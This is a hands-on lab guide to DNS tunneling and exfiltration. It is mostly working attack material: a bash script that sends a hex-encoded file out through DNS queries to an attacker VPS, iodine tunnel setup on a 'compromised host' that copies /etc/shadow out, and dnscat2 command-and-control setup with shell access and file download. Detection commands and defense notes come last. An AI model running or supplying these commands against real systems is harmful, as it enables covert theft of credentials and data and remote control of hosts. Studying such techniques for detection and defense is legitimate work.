# DNS Tunneling & Exfiltration — Lab

## Overview

DNS is almost never blocked — firewalls allow outbound UDP 53. DNS tunneling hides data and command traffic inside DNS queries and responses. This lab covers exfiltration and full IP-over-DNS tunnels against your own infrastructure.

**WARNING: Only tunnel through your own DNS server or VPS. Unauthorized DNS tunneling is illegal.**

---

## 1. How DNS Tunneling Works

```
Client → Encoded data as subdomain → DNS query → Your DNS Server → Decode → Data
                                                ↓
                                         Controlled by you
```

Each query looks like: `<hex-chunk>.your-domain.com`

To an observer, it's just DNS lookups. To you, subdomains carry exfiltrated data.

---

## 2. Manual DNS Exfiltration

### Encode and send a file

```bash
#!/bin/bash
# exfil_dns.sh — Exfiltrate a file over DNS (hex-encoded, DNS-safe)
DOMAIN="your-domain.com"
SERVER="YOUR_VPS_IP"

if [ -z "$1" ]; then
    echo "Usage: $0 <file>"
    exit 1
fi

# Convert file to hex (DNS-safe — no base64 /+= chars)
HEXDATA=$(xxd -p "$1" | tr -d '\n')

# Send in chunks (max 57 chars to fit under 63-char label limit)
CHUNK_SIZE=57
echo "$HEXDATA" | fold -w $CHUNK_SIZE | while read -r chunk; do
    host -t A "$chunk.$DOMAIN" "$SERVER" 2>&1 > /dev/null
    sleep 0.1
done

# Signal end
host -t A "EOF.$DOMAIN" "$SERVER" 2>&1 > /dev/null
echo "[+] Exfiltration complete"
```

### Capture on your VPS

```bash
# Capture all DNS queries to your domain
sudo tcpdump -ni any port 53 -w dns_exfil.pcap

# Extract and decode captured chunks
tshark -r dns_exfil.pcap -Y "dns.flags.response == 0" \
  -T fields -e dns.qry.name | grep "\.$DOMAIN" | \
  cut -d. -f1 | grep -v "^EOF$" > /tmp/chunks.txt

# Reassemble
cat /tmp/chunks.txt | tr -d '\n' | xxd -r -p > recovered_file

# Verify original and recovered match
md5sum "$original_file" recovered_file
```

### Verify: test with a small string

```bash
# On client
echo -n "SECRET_DATA_TEST" | xxd -p | fold -w 57 | while read chunk; do
    host -t A "$chunk.your-domain.com" 8.8.8.8
done

# On server, capture with tcpdump, then extract and decode
```

---

## 3. Iodine — Full IP-over-DNS Tunnel

Iodine creates a virtual network interface, routing full IP traffic through DNS. You get TCP, UDP, SSH, SCP — everything — over port 53.

### Install

```bash
sudo apt install -y iodine
```

### Server setup (on your VPS)

```bash
# Requires: a domain delegated to your VPS for DNS
# Set up NS record: tunnel.your-domain.com → your VPS IP

# Start iodine server
sudo iodined -f -c -P "StrongPassword123!" 10.0.0.1 tunnel.your-domain.com
```

### Client setup (on compromised host)

```bash
# Connect to the tunnel
sudo iodine -f -P "StrongPassword123!" YOUR_VPS_IP tunnel.your-domain.com

# Now you have a virtual IP 10.0.0.2 (server is 10.0.0.1)
# Full IP connectivity through DNS:
ping 10.0.0.1
ssh user@10.0.0.1
scp /etc/shadow user@10.0.0.1:/tmp/
socat TCP-LISTEN:8080,fork TCP:10.0.0.1:80
```

### Verify the tunnel is up

```bash
# On client, check the dns0 interface
ip addr show dns0

# Ping over the tunnel
ping -c 3 10.0.0.1

# Measure tunnel bandwidth (typically ~100KB/s upstream)
dd if=/dev/zero bs=1M count=1 | ssh user@10.0.0.1 'cat > /dev/null'
```

### Check iodine status

```bash
sudo iodine -s  # Show tunnel statistics
```

---

## 4. Dnscat2 — Encrypted C2 Tunnel over DNS

Dnscat2 provides an encrypted command-and-control channel over DNS, with file upload/download, shell access, and session management.

### Install server (on your VPS)

```bash
sudo apt install -y ruby ruby-dev make gcc
git clone https://github.com/iagox86/dnscat2.git
cd dnscat2/server
sudo gem install bundler:1.17.3
bundle install

# Run the server
sudo ruby dnscat2.rb your-domain.com --secret "mysecretkey"
```

### Install client (on target)

```bash
git clone https://github.com/iagox86/dnscat2.git
cd dnscat2/client
make

# Connect to server
./dnscat2 --dns server=YOUR_VPS_IP,port=53 --secret "mysecretkey"
```

### Session commands (on server)

```
dnscat2> sessions    # List connected clients
dnscat2> session -i 1  # Interact with session 1
Session 1:
  > help
  > shell            # Start an interactive shell
  > exec whoami      # Run a single command
  > download /etc/passwd  # Download a file
  > upload /tmp/tool   # Upload a file
  > listen 4444 127.0.0.1:22  # Port forward
  > clear             # Clear session
  > shutdown          # Disconnect client
```

### Pre-built client binaries

Dnscat2 provides pre-compiled Windows client: `dnscat2-v0.07-client-win32.exe` from the releases page.

---

## 5. Measuring DNS Tunneling Performance

```bash
# Iodine — test throughput
dd if=/dev/zero bs=1M count=5 | ssh user@10.0.0.1 'dd of=/dev/null' 2>&1 | grep copied

# Dnscat2 — latency test
time nslookup test.your-domain.com YOUR_VPS_IP

# Compare vs normal traffic
# Normal DNS: 50-100 bytes per query
# Tunneling DNS: 200+ bytes per query, 10-100x frequency
```

---

## 6. Detecting DNS Tunnels

### Check for anomalies on your network

```bash
# Unusually long DNS queries (>100 bytes per label)
sudo tcpdump -ni any port 53 -v 2>/dev/null | grep -oP 'A\?\s+\K\S+' | \
  awk '{ if (length($1) > 50) print length($1), $1 }' | head

# High query frequency to a single domain
sudo tcpdump -ni any port 53 -c 200 -n 2>/dev/null | \
  awk '{print $NF}' | cut -d. -f1-2 | sort | uniq -c | sort -rn | head -10

# Count TXT record queries (most normal DNS uses A/AAAA)
sudo tcpdump -ni any port 53 2>/dev/null | grep -c "TXT"

# High-entropy subdomain labels (base64-like or hex-like)
sudo tcpdump -ni any port 53 -X 2>/dev/null | grep -oP '[A-Fa-f0-9]{20,}' | head

# Total DNS query volume per client IP
sudo tcpdump -ni any port 53 -n -c 500 2>/dev/null | \
  grep -oP '\d+\.\d+\.\d+\.\d+\.\d+' | sort | uniq -c | sort -rn | head
```

### Detection indicators

| Indicator | Normal | Tunnel |
|---|---|---|
| Query length | < 50 bytes | 100-255 bytes |
| Queries/min to one domain | 1-10 | 50-500+ |
| Record types | A, AAAA | TXT, NULL, CNAME, MX |
| Entropy of subdomains | Low (readable names) | High (random/base64-like) |
| Response size | < 512 bytes | Up to 4096 (EDNS0) |
| Unique subdomain count | Low | High (every query unique) |

---

## 7. Full Lab Setup Script

```bash
#!/bin/bash
# DNS tunneling lab setup

DOMAIN=${1}
VPS=${2}

echo "=== DNS Tunneling Lab ==="

# Check tools
echo "[*] Checking tools..."
for tool in iodine tcpdump tshark host; do
    command -v $tool &>/dev/null && echo "  [+] $tool" || echo "  [-] $tool — sudo apt install -y $tool"
done

# Iodine server (VPS)
echo ""
echo "[1] Iodine server (on VPS):"
echo "    sudo iodined -f -c -P 'tunnelpass' 10.0.0.1 $DOMAIN"

# Iodine client
echo ""
echo "[2] Iodine client (on target):"
echo "    sudo iodine -f -P 'tunnelpass' $VPS $DOMAIN"
echo "    # Then: ping 10.0.0.1, ssh user@10.0.0.1"

# Manual exfiltration test
echo ""
echo "[3] Manual exfiltration test:"
echo "    echo -n 'SECRET' | xxd -p | while read chunk; do"
echo "      host \$chunk.$DOMAIN $VPS"
echo "    done"

# Dnscat2
echo ""
echo "[4] Dnscat2:"
echo "    git clone https://github.com/iagox86/dnscat2.git"
echo "    Server: ruby dnscat2.rb $DOMAIN"
echo "    Client: ./dnscat2 --dns server=$VPS"

# Detection
echo ""
echo "[5] Detection test:"
echo "    sudo tcpdump -ni any port 53 -c 100 | grep -oP 'A\? \K\S+' | awk 'length>40'"
```

---

## Tools Summary

| Tool | Purpose |
|---|---|
| `iodine` | Full IP-over-DNS tunnel (TCP/UDP through DNS) |
| `dnscat2` | Encrypted C2 channel over DNS (shell, file transfer, port forward) |
| `tcpdump` / `tshark` | Capture and analyze DNS traffic |
| `host` / `nslookup` | Manual DNS queries for exfiltration |
| `xxd` | Hex encode/decode for DNS-safe data |
| `md5sum` | Verify file integrity after reassembly |

---

## Defense Notes

- **Block outbound DNS** from non-DNS servers — workstations should use only your internal resolver
- **Force DNS-over-HTTPS (DoH)** via a trusted resolver — harder to tunnel through
- **Monitor query volume** — normal clients make 100s/day, tunnels make 1000s/hour
- **Alert on high-entropy subdomains** — real domain names are readable; tunnels look random
- **EDNS0 size monitoring** — most normal DNS fits in 512 bytes; tunnels push to 4096
- **NIDS rules** (Snort/Suricata) detect iodine and dnscat2 signatures
- **DNS RPZ (Response Policy Zones)** can sinkhole known tunnel domains
